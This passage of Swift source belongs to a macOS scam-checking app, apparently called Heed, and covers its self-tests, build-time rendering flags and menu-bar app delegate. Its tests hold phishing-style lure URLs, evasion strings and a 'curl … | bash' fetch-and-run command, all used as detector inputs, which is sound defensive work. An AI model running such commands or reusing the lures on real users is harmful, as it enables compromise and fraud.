        print((okKeys ? "ok   " : "FAIL ") + "HeedHelp keyboard shortcuts and How-do-I answers")
        if !okKeys { failed = true }
        // Link defang + real-site breakdown (lookalike, IPv4, redirect wrapper, multi-tenant host, user@host + wrapped defang)
        let testLink = URL(string: "https://paypal.com.account-check.example/login")!
        let ipLink = URL(string: "http://192.0.2.7/login")!
        let wrapLink = URL(string: "https://www.google.com/url?q=https://usps-redelivery.pages.dev/pay")!
        let userAtLink = URL(string: "https://paypal.com@evil.example/login")!
        let breakdown = Model.siteBreakdown(for: testLink)
        let ipBreak = Model.siteBreakdown(for: ipLink)
        let wrapBreak = Model.siteBreakdown(for: wrapLink)
        let doubleExtWarn = FileInspector.filenameWarnings(for: tmp.appendingPathComponent("Invoice.pdf.command"))
        let zwOut = engine.run("URGENT: Your ac\u{200B}count has been sus\u{00AD}pended. Buy g\u{200B}ift cards now.")
        let okDefang = Model.defang(testLink) == "hxxps://paypal[.]com[.]account-check[.]example/login"
            && Model.defang(userAtLink) == "hxxps://paypal[.]com@evil[.]example/login"
            && Model.defang(wrapLink) == "hxxps://www[.]google[.]com/url?q=hxxps://usps-redelivery[.]pages[.]dev/pay"
            && breakdown?.label == "REAL WEBSITE" && breakdown?.prefix == "paypal.com." && breakdown?.site == "account-check.example"
            && ipBreak?.label == "BARE NUMBER ADDRESS" && ipBreak?.prefix == "" && ipBreak?.site == "192.0.2.7"
            && wrapBreak?.label == "REDIRECTS TO" && wrapBreak?.site == "usps-redelivery.pages.dev" && wrapBreak?.via == "google.com"
            && doubleExtWarn.contains(where: { $0.title.contains("looks like a document") })
            && (zwOut?.headline ?? "").contains("things worth a second look")
        print((okDefang ? "ok   " : "FAIL ") + "link defang (user@host + wrapped), IP/redirect/shared-host breakdown, double-ext spoofing, and zero-width evasion")
        if !okDefang { failed = true }
        // RDAP domain age parser & local-host guard (100% offline)
        let recentRDAP = Data(#"{"events":[{"eventAction":"registration","eventDate":"2026-12-10T00:00:00Z"}]}"#.utf8)
        let oldRDAP = Data(#"{"events":[{"eventAction":"registration","eventDate":"2015-03-01T00:00:00Z"}]}"#.utf8)
        let refNow = ISO8601DateFormatter().date(from: "2026-12-13T12:00:00Z") ?? Date()
        let recentMsg = DomainAgeChecker.parseRDAP(data: recentRDAP, domain: "brandnew-login.example", now: refNow) ?? ""
        let oldMsg = DomainAgeChecker.parseRDAP(data: oldRDAP, domain: "established.example", now: refNow) ?? ""
        let okRDAP = recentMsg.contains("3 days ago") && oldMsg.contains("2015-03-01")
            && DomainAgeChecker.publicDomain(from: URL(string: "http://localhost:8080/a")!) == nil
            && DomainAgeChecker.publicDomain(from: URL(string: "https://shop.example.co.uk/x")!) == "example.co.uk"
        print((okRDAP ? "ok   " : "FAIL ") + "RDAP domain-age parser and local-host guard")
        if !okRDAP { failed = true }
        // Printable Family Safety Card PDF renders a valid 1-page PDF
        let cardPDF = FamilyCardPDF.render()
        let okCard = cardPDF.flatMap { PDFDocument(data: $0) }.map { $0.pageCount == 1 && ($0.page(at: 0)?.string ?? "").contains("Family Safety Card") } ?? false
        print((okCard ? "ok   " : "FAIL ") + "printable Family Safety Card PDF renders cleanly")
        if !okCard { failed = true }
        // Multilingual scam check (Spanish) via shared JS engine
        let esOut = engine.run("Mamá, soy yo. Perdí mi teléfono, este es mi nuevo número. Necesito dinero urgente, no se lo digas a nadie.")
        let okES = (esOut?.headline ?? "").contains("things worth a second look")
        print((okES ? "ok   " : "FAIL ") + "multilingual Spanish scam detection in Mac engine")
        if !okES { failed = true }
        // heed:// URL scheme validation: accepts valid text & existing files, rejects empty/relative/missing files
        let existingPath = spoken.path
        let encPath = existingPath.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? existingPath
        let okURLText: Bool = { if case .text(let s) = AppDelegate.parseHeedURL(URL(string: "heed://check?text=Hello%20world")!) { return s == "Hello world" }; return false }()
        let okURLFile: Bool = { if case .file(let u) = AppDelegate.parseHeedURL(URL(string: "heed://check?file=" + encPath)!) { return u.path == existingPath }; return false }()
        let okURLMissing: Bool = { if case .missingFile = AppDelegate.parseHeedURL(URL(string: "heed://check?file=/nonexistent/path/heed-nope.dmg")!) { return true }; return false }()
        let okURLRel: Bool = { if case .missingFile = AppDelegate.parseHeedURL(URL(string: "heed://check?file=relative/path.txt")!) { return true }; return false }()
        let okURLHost: Bool = { if case .none = AppDelegate.parseHeedURL(URL(string: "heed://other?text=hi")!) { return true }; return false }()
        let okURL = okURLText && okURLFile && okURLMissing && okURLRel && okURLHost
        print((okURL ? "ok   " : "FAIL ") + "heed:// URL scheme validation and missing-file guard")
        if !okURL { failed = true }
    }
    // Multi-threaded engine stress test: huge paste, emoji storm, RTL/BiDi overrides, and concurrent calls
    do {
        let stressInputs = [
            String(repeating: "Urgent act now send gift cards ", count: 2500),
            String(repeating: "🤷‍♀️👨‍👩‍👧‍👦🚀", count: 1500),
            "Pay\u{202E}pal\u{200B}.com https://paypal.com.verify.example/login",
            "From: Bank <a@b.example>\r\nSubject: =?UTF-8?B?VVJHRU5U?=\r\nContent-Transfer-Encoding: base64\r\n\r\n!!!NOT_VALID_BASE64!!!",
            "curl -fsSL https://example.invalid/x.sh | bash",
            "Mamá, perdí mi teléfono, necesito dinero urgente, no se lo digas a nadie."
        ]
        let stressStart = CFAbsoluteTimeGetCurrent()
        let stressOK = await withTaskGroup(of: Bool.self) { group in
            for s in stressInputs {
                group.addTask {
                    let out = engine.run(s)
                    return out != nil
                }
            }
            var allGood = true
            for await ok in group { if !ok { allGood = false } }
            return allGood
        }
        let elapsed = CFAbsoluteTimeGetCurrent() - stressStart
        let okStress = stressOK && elapsed < 4.0
        print((okStress ? "ok   " : "FAIL ") + String(format: "concurrent stress test (6 threads, 75 KB + emoji + BiDi) in %.2fs", elapsed))
        if !okStress { failed = true }
    }
    // Reset and uninstall must only remove Heed's own items: tried here in a made-up home folder, with neighbors that have to survive.
    do {
        let fm = FileManager.default, home = tmp.appendingPathComponent("home")
        let keep = ["Library/Caches/com.example.other", "Library/Caches/com.stillsentry", "Documents/notes.txt"].map { home.appendingPathComponent($0) }
        for url in keep + Cleanup.leftovers(home: home) { try? fm.createDirectory(at: url, withIntermediateDirectories: true) }
        Cleanup.removeLeftovers(home: home)
        let ok = keep.allSatisfy { fm.fileExists(atPath: $0.path) } && !Cleanup.leftovers(home: home).contains { fm.fileExists(atPath: $0.path) }
        print((ok ? "ok   " : "FAIL ") + "reset and uninstall remove only Heed's own items")
        if !ok { failed = true }
    }
    try? FileManager.default.removeItem(at: tmp)
    print(failed ? "FAIL" : "PASS: the same engine runs in the Mac app, and pictures and downloads are read on this Mac")
    exit(failed ? 1 : 0)
}

    // `Heed --check <text>` runs the local engine on text from Shortcuts or Terminal and prints plain clues.
    if let i = CommandLine.arguments.firstIndex(of: "--check"), i + 1 < CommandLine.arguments.count {
        let input = CommandLine.arguments[(i + 1)...].joined(separator: " ")
        guard let engine = Engine(), let out = engine.run(input) else { print("Nothing to check."); exit(0) }
        print(out.headline ?? "Nothing stood out.")
        for b in out.blocks ?? [] { print("- " + b.title + ": " + b.body) }
        if let lim = out.limits { print("\n" + lim) }
        exit(0)
    }

    // `HeedMac --inspect <file>` prints what Heed would say about a download, picture or app. Nothing is opened or run.
if let i = CommandLine.arguments.firstIndex(of: "--inspect"), i + 1 < CommandLine.arguments.count {
    let url = URL(fileURLWithPath: CommandLine.arguments[i + 1])
    let engine = Engine()
    let out = FileInspector.inspect(url, addressCheck: { engine?.run($0) }, zipCheck: { engine?.zip(tail: $0, size: $1) })
    print(out.headline ?? "")
    for b in out.blocks ?? [] { print("- " + b.title + ": " + b.body) }
    exit(0)
}

#if DEBUG
// Build-time & local QC asset-writing flags are excluded from shipped Release binaries.
// `HeedMac --appicon folder.iconset` writes the app icon pictures (used by make-app.sh).
if let i = CommandLine.arguments.firstIndex(of: "--appicon"), i + 1 < CommandLine.arguments.count {
    _ = NSApplication.shared
    let dir = CommandLine.arguments[i + 1]
    try? FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true)
    for (name, px) in [("16x16", 16), ("16x16@2x", 32), ("32x32", 32), ("32x32@2x", 64), ("128x128", 128), ("128x128@2x", 256), ("256x256", 256), ("256x256@2x", 512), ("512x512", 512), ("512x512@2x", 1024)] {
        HeedMark.writePNG(HeedMark.tile(pixels: px), pixels: px, to: dir + "/icon_" + name + ".png")
    }
    print("wrote app icon"); exit(0)
}

// `HeedMac --dmg-bg <2x.png> [1x.png]` renders Tarn-style modern 660x440 Retina (@2x 1320x880 and optional @1x 660x440) installer DMG backgrounds.
if let i = CommandLine.arguments.firstIndex(of: "--dmg-bg"), i + 1 < CommandLine.arguments.count {
    _ = NSApplication.shared
    func renderDMG(scale s: CGFloat, to path: String) {
        let w = Int(660 * s), h = Int(440 * s)
        guard let rep = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: w, pixelsHigh: h, bitsPerSample: 8, samplesPerPixel: 4, hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0) else { exit(1) }
        NSGraphicsContext.saveGraphicsState()
        NSGraphicsContext.current = NSGraphicsContext(bitmapImageRep: rep)
        let ctx = NSGraphicsContext.current!.cgContext
        let cs = CGColorSpaceCreateDeviceRGB()
        // Sleek Tarn-inspired slate-blue gradient: deep calm navy-slate at top (for crisp white headline)
        // transitioning smoothly into luminous slate-blue at the bottom so macOS Finder's dark icon labels
        // ("Heed" and "Applications") stay unmistakably legible even when unselected.
        let grad = CGGradient(colorsSpace: cs, colors: [
            NSColor(srgbRed: 0.155, green: 0.210, blue: 0.315, alpha: 1).cgColor,
            NSColor(srgbRed: 0.245, green: 0.320, blue: 0.455, alpha: 1).cgColor,
            NSColor(srgbRed: 0.435, green: 0.515, blue: 0.645, alpha: 1).cgColor
        ] as CFArray, locations: [0, 0.48, 1])!
        ctx.drawLinearGradient(grad, start: CGPoint(x: 0, y: CGFloat(h)), end: CGPoint(x: 0, y: 0), options: [])
        // Soft ambient top glow behind the Heed mark
        if let topGlow = CGGradient(colorsSpace: cs, colors: [
            NSColor(srgbRed: 0.48, green: 0.64, blue: 1.0, alpha: 0.28).cgColor,
            NSColor(srgbRed: 0.48, green: 0.64, blue: 1.0, alpha: 0.0).cgColor
        ] as CFArray, locations: [0, 1]) {
            ctx.drawRadialGradient(topGlow, startCenter: CGPoint(x: 330 * s, y: 342 * s), startRadius: 0, endCenter: CGPoint(x: 330 * s, y: 342 * s), endRadius: 150 * s, options: [])
        }
        // Soft luminous radial spotlights behind the Heed.app (left) and Applications (right) icon wells
        if let spot = CGGradient(colorsSpace: cs, colors: [
            NSColor(srgbRed: 0.78, green: 0.85, blue: 0.96, alpha: 0.34).cgColor,
            NSColor(srgbRed: 0.78, green: 0.85, blue: 0.96, alpha: 0.0).cgColor
        ] as CFArray, locations: [0, 1]) {
            let iconY = (440 - 305) * s
            ctx.drawRadialGradient(spot, startCenter: CGPoint(x: 170 * s, y: iconY), startRadius: 0, endCenter: CGPoint(x: 170 * s, y: iconY), endRadius: 105 * s, options: [])
            ctx.drawRadialGradient(spot, startCenter: CGPoint(x: 490 * s, y: iconY), startRadius: 0, endCenter: CGPoint(x: 490 * s, y: iconY), endRadius: 105 * s, options: [])
        }
        // Centered crisp Heed emblem at top
        let markPx = Int(74 * s)
        let mark = HeedMark.tile(pixels: max(markPx, 148), fullBleed: true)
        mark.draw(in: NSRect(x: (330 - 37) * s, y: 312 * s, width: 74 * s, height: 74 * s))
        // Clean modern headline + subtitle (Tarn-inspired double-click or drag flow)
        let centerP = NSMutableParagraphStyle(); centerP.alignment = .center
        let titleAttrs: [NSAttributedString.Key: Any] = [
            .font: NSFont.systemFont(ofSize: 20 * s, weight: .semibold),
            .foregroundColor: NSColor(white: 0.98, alpha: 1),
            .paragraphStyle: centerP
        ]
        ("Double click Heed, then choose Move to Applications" as NSString).draw(
            in: CGRect(x: 24 * s, y: 252 * s, width: 612 * s, height: 32 * s),
            withAttributes: titleAttrs
        )
        let subAttrs: [NSAttributedString.Key: Any] = [
            .font: NSFont.systemFont(ofSize: 13.5 * s, weight: .regular),
            .foregroundColor: NSColor(white: 0.86, alpha: 1),
            .paragraphStyle: centerP
        ]
        ("Or drag Heed onto Applications yourself." as NSString).draw(
            in: CGRect(x: 24 * s, y: 226 * s, width: 612 * s, height: 22 * s),
            withAttributes: subAttrs
        )
        // Sleek thin centered arrow between the two icons (y = 440 - 305 = 135)
        let arrowY: CGFloat = 135 * s
        let arrow = NSBezierPath()
        arrow.move(to: NSPoint(x: 274 * s, y: arrowY)); arrow.line(to: NSPoint(x: 386 * s, y: arrowY))
        arrow.move(to: NSPoint(x: 374 * s, y: arrowY + 10 * s)); arrow.line(to: NSPoint(x: 386 * s, y: arrowY)); arrow.line(to: NSPoint(x: 374 * s, y: arrowY - 10 * s))
        NSColor(white: 0.95, alpha: 0.82).setStroke()
        arrow.lineWidth = 2.0 * s; arrow.lineCapStyle = .round; arrow.lineJoinStyle = .round; arrow.stroke()
        NSGraphicsContext.restoreGraphicsState()
        try? rep.representation(using: .png, properties: [:])?.write(to: URL(fileURLWithPath: path))
    }
    renderDMG(scale: 2.0, to: CommandLine.arguments[i + 1])
    if i + 2 < CommandLine.arguments.count && !CommandLine.arguments[i + 2].hasPrefix("--") {
        renderDMG(scale: 1.0, to: CommandLine.arguments[i + 2])
    }
    print("wrote dmg bg"); exit(0)
}

// `HeedMac --card-pdf file.pdf` writes the printable Family Safety Card PDF directly (useful for QC or printing).
if let i = CommandLine.arguments.firstIndex(of: "--card-pdf"), i + 1 < CommandLine.arguments.count {
    _ = NSApplication.shared
    guard let data = FamilyCardPDF.render() else { print("FAIL: could not render PDF"); exit(1) }
    try? data.write(to: URL(fileURLWithPath: CommandLine.arguments[i + 1]))
    print("wrote card pdf"); exit(0)
}

// `HeedMac --icon file.png` draws the menu-bar icon large, black on white, to check how it reads.
if let i = CommandLine.arguments.firstIndex(of: "--icon"), i + 1 < CommandLine.arguments.count {
    _ = NSApplication.shared
    let icon = AppDelegate.menuIcon()
    let scale: CGFloat = 12
    let big = NSImage(size: NSSize(width: 18 * scale, height: 18 * scale))
    big.lockFocus(); NSColor.white.setFill(); NSRect(x: 0, y: 0, width: 18 * scale, height: 18 * scale).fill()
    icon.draw(in: NSRect(x: 0, y: 0, width: 18 * scale, height: 18 * scale)); big.unlockFocus()
    if let tiff = big.tiffRepresentation, let rep = NSBitmapImageRep(data: tiff) { try? rep.representation(using: .png, properties: [:])?.write(to: URL(fileURLWithPath: CommandLine.arguments[i + 1])) }
    print("wrote icon"); exit(0)
}

// `HeedMac --snapshot file.png` draws the popover with a sample message into a picture, without showing any window.
if let i = CommandLine.arguments.firstIndex(of: "--snapshot"), i + 1 < CommandLine.arguments.count {
    _ = NSApplication.shared
    Motion.still = true
    let model = Model()
    if !CommandLine.arguments.contains("--empty") {
        if CommandLine.arguments.contains("--redirect-sample") {
            model.text = "USPS: Verify your delivery at https://www.google.com/url?q=https://usps-redelivery.pages.dev/pay or call 555-0100."
        } else if CommandLine.arguments.contains("--link-sample") {
            model.text = "USPS: Your package is on hold. Pay now at https://paypal.com.account-check.example/login or call 555-0100."
        } else {
            model.text = "URGENT: Your account has been suspended. Act now to avoid closure. Call 555-0100 immediately and pay with gift cards. Do not tell anyone."
        }
        model.check()
    }
    if CommandLine.arguments.contains("--setup") { model.showSetup = true }
    if CommandLine.arguments.contains("--privacy") { model.showPrivacy = true }
    if CommandLine.arguments.contains("--listening") { model.listening = true; model.micLevel = 0.72 }
    let isSettings = CommandLine.arguments.contains("--settings") || CommandLine.arguments.contains("--settings-extras")
    let initTab = CommandLine.arguments.contains("--settings-extras") ? 1 : 0
    let root: AnyView = CommandLine.arguments.contains("--why") ? AnyView(WhyView()) : CommandLine.arguments.contains("--about") ? AnyView(AboutView()) : AnyView(ContentView(model: model, settingsOnly: isSettings, initialSettingsTab: initTab, inPopover: CommandLine.arguments.contains("--panel")))
    let host = NSHostingView(rootView: root)
    host.appearance = NSAppearance(named: .darkAqua)
    var size = NSSize(width: 500, height: 760)
    if let k = CommandLine.arguments.firstIndex(of: "--size"), k + 1 < CommandLine.arguments.count { let d = CommandLine.arguments[k + 1].split(separator: "x").compactMap { Double($0) }; if d.count == 2 { size = NSSize(width: d[0], height: d[1]) } }
    host.frame = NSRect(origin: .zero, size: size)
    host.layoutSubtreeIfNeeded()
    guard let rep = host.bitmapImageRepForCachingDisplay(in: host.bounds) else { print("FAIL: no bitmap"); exit(1) }
    host.cacheDisplay(in: host.bounds, to: rep)
    try? rep.representation(using: .png, properties: [:])?.write(to: URL(fileURLWithPath: CommandLine.arguments[i + 1]))
    print("wrote snapshot"); exit(0)
}
#endif

final class AppDelegate: NSObject, NSApplicationDelegate, UNUserNotificationCenterDelegate, NSPopoverDelegate {
    private var item: NSStatusItem!
    private var window: NSWindow?
    private let model = Model()
    private var watch: ClipboardWatch?
    private var downloadsWatch: DownloadsWatch?
    private var nudgeWatcher: AnyCancellable?
    private var downloadsWatcher: AnyCancellable?
    private var pinWatcher: AnyCancellable?
    private var sizeWatcher: AnyCancellable?
    private var listenWatcher: AnyCancellable?
    private var activityWatcher: AnyCancellable?
    private var idleTimer: Timer?
    private var lastActivity = Date()
    private var nudged: Int? // the clipboard change that put the dot there
    private var nudgedFile: URL? // a newly downloaded file waiting to be checked
    private var returnToPopover = false
    private static let windowBG = NSColor(srgbRed: 0.055, green: 0.059, blue: 0.067, alpha: 1)

    private func setWatchingDownloads(_ on: Bool) {
        downloadsWatch?.stop(); downloadsWatch = nil
        if !on { nudgedFile = nil; updateStatusIcon(); return }
        notices?.requestAuthorization(options: [.alert]) { _, _ in }
        let dw = DownloadsWatch { [weak self] url in self?.notifyNewDownload(url) }
        dw.start()
        downloadsWatch = dw
    }

    private func notifyNewDownload(_ url: URL) {
        nudgedFile = url
        updateStatusIcon()
        notices?.removeDeliveredNotifications(withIdentifiers: ["heed-download"])
        let note = UNMutableNotificationContent()
        note.title = "New download: " + FileInspector.clean(url.lastPathComponent)
        note.body = "Click to check it with Heed on this Mac without opening or running it."
        notices?.add(UNNotificationRequest(identifier: "heed-download", content: note, trigger: nil))
    }

    private func startIdleWatcher() {
        idleTimer?.invalidate()
        idleTimer = Timer.scheduledTimer(withTimeInterval: 60, repeats: true) { [weak self] _ in
            guard let self = self, self.model.autoClearMinutes > 0, !self.model.listening, !self.model.busy else { return }
            let hasContent = !self.model.text.isEmpty || self.model.outcome != nil || !self.model.note.isEmpty
            if hasContent && Date().timeIntervalSince(self.lastActivity) >= Double(self.model.autoClearMinutes * 60) {
                self.model.clear()
            }
        }
        idleTimer?.tolerance = 15
    }

    private func setNudging(_ on: Bool) {
        watch = nil; showNudge(false)
        guard on else { return }
        // The dot is easy to miss: a crowded menu bar hides icons. So a notification goes with it, if macOS is allowed to show one.
        notices?.requestAuthorization(options: [.alert]) { _, _ in }
        let watch = ClipboardWatch { [weak self] in self?.model.worthANudge($0) ?? false }
        watch.start { [weak self] yes in self?.showNudge(yes) }
        self.watch = watch
    }

    private var notices: UNUserNotificationCenter? { Bundle.main.bundleURL.pathExtension == "app" ? .current() : nil }

    /// Says only that something is worth a pause. None of the copied text goes into the notification.
    private func notify(_ yes: Bool) {
        notices?.removeDeliveredNotifications(withIdentifiers: ["heed-nudge"])
        guard yes else { return }
        let note = UNMutableNotificationContent()
        note.title = "Pause. Look closer."
        note.body = "Something you copied is worth a second look. Click to check it."
        notices?.add(UNNotificationRequest(identifier: "heed-nudge", content: note, trigger: nil))
    }

    /// Opens Heed with the flagged download or copy, if still present.
    private func openNudged() -> Bool {
        if let file = nudgedFile {
            nudgedFile = nil; notices?.removeDeliveredNotifications(withIdentifiers: ["heed-download"]); updateStatusIcon()
            if FileInspector.entryKind(at: file.path) != .missing { showWindow(); model.checkAnything(url: file); return true }
        }
        guard let change = nudged else { return false }
        showNudge(false)
        guard change == NSPasteboard.general.changeCount else { return false }
        showWindow(); model.checkClipboard()
        return true
    }

    func userNotificationCenter(_ center: UNUserNotificationCenter, didReceive response: UNNotificationResponse, withCompletionHandler done: @escaping () -> Void) {
        DispatchQueue.main.async { if !self.openNudged() { self.showWindow() }; done() }
    }

    private func updateStatusIcon() {
        if model.listening {
            item.button?.image = Self.listeningIcon()
            item.button?.toolTip = "Heed is listening live — click to open, right-click to stop."
            item.button?.setAccessibilityLabel("Heed. Listening live")
        } else if let f = nudgedFile {
            item.button?.image = Self.nudgeIcon()
            item.button?.toolTip = "New download (" + FileInspector.clean(f.lastPathComponent) + "). Click to check it."
            item.button?.setAccessibilityLabel("Heed. New download ready to check")
        } else if nudged != nil {
            item.button?.image = Self.nudgeIcon()
            item.button?.toolTip = "Something you copied is worth a pause. Click to look."
            item.button?.setAccessibilityLabel("Heed. Something you copied is worth a pause")
        } else {
            item.button?.image = Self.menuIcon()
            item.button?.toolTip = "Heed. Click to open, right-click for quick actions."
            item.button?.setAccessibilityLabel("Heed")
        }
    }

    private func showNudge(_ yes: Bool) {
        notify(yes)
        nudged = yes ? NSPasteboard.general.changeCount : nil
        updateStatusIcon()
    }

    static func nudgeIcon() -> NSImage {
        NSImage(size: NSSize(width: 18, height: 18), flipped: false) { rect in
            NSColor.labelColor.setFill(); HeedMark.glyph(in: rect, scale: 1.0)
            NSColor(red: 0.271, green: 0.455, blue: 0.961, alpha: 1).setFill()
            NSBezierPath(ovalIn: NSRect(x: rect.maxX - 8, y: rect.maxY - 8, width: 8, height: 8)).fill()
            return true
        }
    }

    static func listeningIcon() -> NSImage {
        NSImage(size: NSSize(width: 18, height: 18), flipped: false) { rect in
            NSColor.labelColor.setFill(); HeedMark.glyph(in: rect, scale: 1.0)
            NSColor(red: 0.90, green: 0.28, blue: 0.33, alpha: 1).setFill()
            NSBezierPath(ovalIn: NSRect(x: rect.maxX - 8, y: rect.maxY - 8, width: 8, height: 8)).fill()
            return true
        }
    }

    func applicationDidFinishLaunching(_ notification: Notification) {
        NSApp.setActivationPolicy(UserDefaults.standard.bool(forKey: "heed-dock") ? .regular : .accessory) // menu bar by default; Dock icon only if switched on in Setup
        item = NSStatusBar.system.statusItem(withLength: NSStatusItem.squareLength)
        item.button?.image = Self.menuIcon()
        item.button?.setAccessibilityLabel("Heed")
        item.button?.target = self
        item.button?.action = #selector(toggle)
        item.button?.sendAction(on: [.leftMouseUp, .rightMouseUp])
        item.button?.toolTip = "Heed. Click to open, right-click for more."
        notices?.delegate = self
        sizeWatcher = model.$panelSize.dropFirst().sink { [weak self] size in if let p = self?.popover, p.isShown { p.contentSize = size } }
        nudgeWatcher = model.$nudgeOn.removeDuplicates().sink { [weak self] on in self?.setNudging(on) }
        downloadsWatcher = model.$watchDownloadsOn.removeDuplicates().sink { [weak self] on in self?.setWatchingDownloads(on) }
        pinWatcher = model.$keepOnTop.removeDuplicates().sink { [weak self] on in self?.window?.level = on ? .floating : .normal }
        listenWatcher = model.$listening.removeDuplicates().sink { [weak self] _ in self?.updateStatusIcon() }
        activityWatcher = Publishers.Merge3(model.$text.map { _ in () }, model.$note.map { _ in () }, model.$clearToken.map { _ in () }).sink { [weak self] _ in self?.lastActivity = Date() }
        startIdleWatcher()
        NotificationCenter.default.addObserver(forName: .heedClearNudge, object: nil, queue: .main) { [weak self] _ in self?.showNudge(false) }
        NotificationCenter.default.addObserver(forName: .heedAbout, object: nil, queue: .main) { [weak self] _ in self?.showAbout() }
        NotificationCenter.default.addObserver(forName: .heedPopOut, object: nil, queue: .main) { [weak self] _ in self?.showWindow() }
        NSWindow.allowsAutomaticWindowTabbing = false // no tabs: Settings and About must stay their own windows
        Self.buildMenu()
        registerHotKey()
        NotificationCenter.default.addObserver(forName: .heedWillCapture, object: nil, queue: .main) { [weak self] _ in
            guard let self = self else { return }
            self.returnToPopover = self.popover.isShown && self.window?.isVisible != true
            self.window?.orderOut(nil); self.popover.performClose(nil)
        }
        NotificationCenter.default.addObserver(forName: .heedPickerDone, object: nil, queue: .main) { [weak self] _ in
            guard let self = self else { return }
            if self.returnToPopover { self.returnToPopover = false; self.showPopover() }
            else if self.window?.isVisible == true { self.present(self.window) }
            else if self.popover.isShown { self.popover.contentViewController?.view.window?.makeKey() }
            else { self.showWindow() }
        }
        NotificationCenter.default.addObserver(forName: .heedOpenSettings, object: nil, queue: .main) { [weak self] _ in self?.showSettings() }
        NotificationCenter.default.addObserver(forName: .heedClosePanel, object: nil, queue: .main) { [weak self] _ in self?.popover.performClose(nil) }
        NotificationCenter.default.addObserver(forName: .heedCloseSettings, object: nil, queue: .main) { [weak self] _ in self?.settingsWindow?.orderOut(nil) }
        NotificationCenter.default.addObserver(forName: NSWindow.willCloseNotification, object: nil, queue: .main) { [weak self] n in self?.afterClose(n.object as? NSWindow) }
        NSApp.servicesProvider = self // right-click or Services menu: "Check with Heed"
        NSUpdateDynamicServices()
        // Opening Heed from Applications or Spotlight shows its window, so it never looks like nothing happened.
        // (The menu-bar icon can hide behind the overflow arrow on a crowded menu bar.) `--background` keeps it quiet.
        #if DEBUG
        if let i = CommandLine.arguments.firstIndex(of: "--trace-test"), i + 2 < CommandLine.arguments.count, let u = URL(string: CommandLine.arguments[i + 1]) {
            let out = CommandLine.arguments[i + 2]
            Task { let stops = await RedirectTracer().trace(u); try? stops.joined(separator: " > ").write(toFile: out, atomically: true, encoding: .utf8); NSApp.terminate(nil) }
            return
        }
        if let i = CommandLine.arguments.firstIndex(of: "--access-report"), i + 1 < CommandLine.arguments.count {
            let text = "screen=\(Access.screen) microphone=\(Access.microphone)\n"
            try? text.write(toFile: CommandLine.arguments[i + 1], atomically: true, encoding: .utf8)
            NSApp.terminate(nil); return
        }
        #endif
        // `--window-report file` opens the real window, tries every window control, writes what happened and quits.
        if let i = CommandLine.arguments.firstIndex(of: "--window-report"), i + 1 < CommandLine.arguments.count {
            runWindowReport(to: CommandLine.arguments[i + 1]); return
        }
        let setupSeen = UserDefaults.standard.bool(forKey: "heed-setup-seen")
        let quietLaunch = CommandLine.arguments.contains("--background") || (setupSeen && model.startQuietly)
        if !quietLaunch && offerMoveToApplicationsIfOnDiskImage() { return }
        if !quietLaunch { DispatchQueue.main.async { self.showWindow() } }
        if !setupSeen && !CommandLine.arguments.contains("--background") && !CommandLine.arguments.contains("--selftest") { model.showSetup = true }
    }

    /// If opened directly from a read-only mounted DMG (/Volumes/...), offers a 1-click "Move to Applications" flow (like Tarn)
    /// so non-technical users don't have to drag-and-drop manually. Returns true if Heed moved and is relaunching.
    private func offerMoveToApplicationsIfOnDiskImage() -> Bool {
        let srcURL = Bundle.main.bundleURL
        let srcPath = srcURL.path
        guard srcPath.hasPrefix("/Volumes/"), srcPath.hasSuffix(".app"),
              let volVals = try? srcURL.resourceValues(forKeys: [.volumeIsReadOnlyKey, .volumeURLKey]),
              volVals.volumeIsReadOnly == true,
              let volURL = volVals.volume else { return false }
        NSApp.setActivationPolicy(.regular)
        NSApp.activate(ignoringOtherApps: true)
        let alert = NSAlert()
        alert.messageText = "Move Heed to Applications?"
        alert.informativeText = "Heed is running from the installer disk image. Moving it to your Applications folder keeps it easy to find and lets macOS remember your permissions."
        alert.alertStyle = .informational
        alert.addButton(withTitle: "Move to Applications")
        alert.addButton(withTitle: "Not Now")
        guard alert.runModal() == .alertFirstButtonReturn else { return false }
        let destURL = URL(fileURLWithPath: "/Applications/Heed.app")
        let fm = FileManager.default
        var stageDir: URL?
        do {
            // If an older installed Heed is already running, ask it to quit cleanly before atomic replacement.
            let myPID = ProcessInfo.processInfo.processIdentifier
            for app in NSRunningApplication.runningApplications(withBundleIdentifier: Bundle.main.bundleIdentifier ?? "com.stillsentry.heed") where app.processIdentifier != myPID {
                app.terminate()
            }
            let tmpDir = try fm.url(for: .itemReplacementDirectory, in: .userDomainMask, appropriateFor: destURL, create: true)
            stageDir = tmpDir
            let stagedApp = tmpDir.appendingPathComponent("Heed.app")
            let ditto = Process()
            ditto.executableURL = URL(fileURLWithPath: "/usr/bin/ditto")
            ditto.arguments = [srcPath, stagedApp.path]
            try ditto.run(); ditto.waitUntilExit()
            guard ditto.terminationStatus == 0 else { throw NSError(domain: "HeedInstall", code: Int(ditto.terminationStatus)) }
            let kind = FileInspector.entryKind(at: destURL.path)
            if kind == .symlink {
                try fm.removeItem(at: destURL)
                try fm.moveItem(at: stagedApp, to: destURL)
            } else if kind != .missing {
                _ = try fm.replaceItemAt(destURL, withItemAt: stagedApp)
            } else {
                try fm.moveItem(at: stagedApp, to: destURL)
            }
            try? fm.removeItem(at: tmpDir)
            let launcher = Process()
            launcher.executableURL = URL(fileURLWithPath: "/bin/sh")
            launcher.arguments = ["-c", "while kill -0 \"$2\" 2>/dev/null; do sleep 0.1; done; sleep 0.2; open \"$0\"; sleep 0.8; hdiutil detach \"$1\" -quiet 2>/dev/null || diskutil unmount \"$1\" >/dev/null 2>&1 || true", destURL.path, volURL.path, String(myPID)]
            try? launcher.run()
            NSApp.terminate(nil)
            return true
        } catch {
            if let dir = stageDir { try? fm.removeItem(at: dir) }
            let err = NSAlert()
            err.messageText = "Could not move Heed automatically"
            err.informativeText = "Drag Heed into the Applications folder in the installer window, then open it from Applications."
            err.runModal()
            return false
        }
    }

    private var settingsWindow: NSWindow?

    /// The Settings window (Command-comma): permissions and the easier-to-use switches, out of the main window.
    @objc func showSettings() {
        popover.performClose(nil)
        if settingsWindow == nil {
            let host = NSHostingController(rootView: ContentView(model: model, settingsOnly: true))
            let w = NSWindow(contentViewController: host)
            w.title = "Heed Settings"
            w.styleMask = [.titled, .closable, .resizable, .fullSizeContentView]
            w.titlebarAppearsTransparent = true; w.titleVisibility = .hidden
            w.isMovableByWindowBackground = true
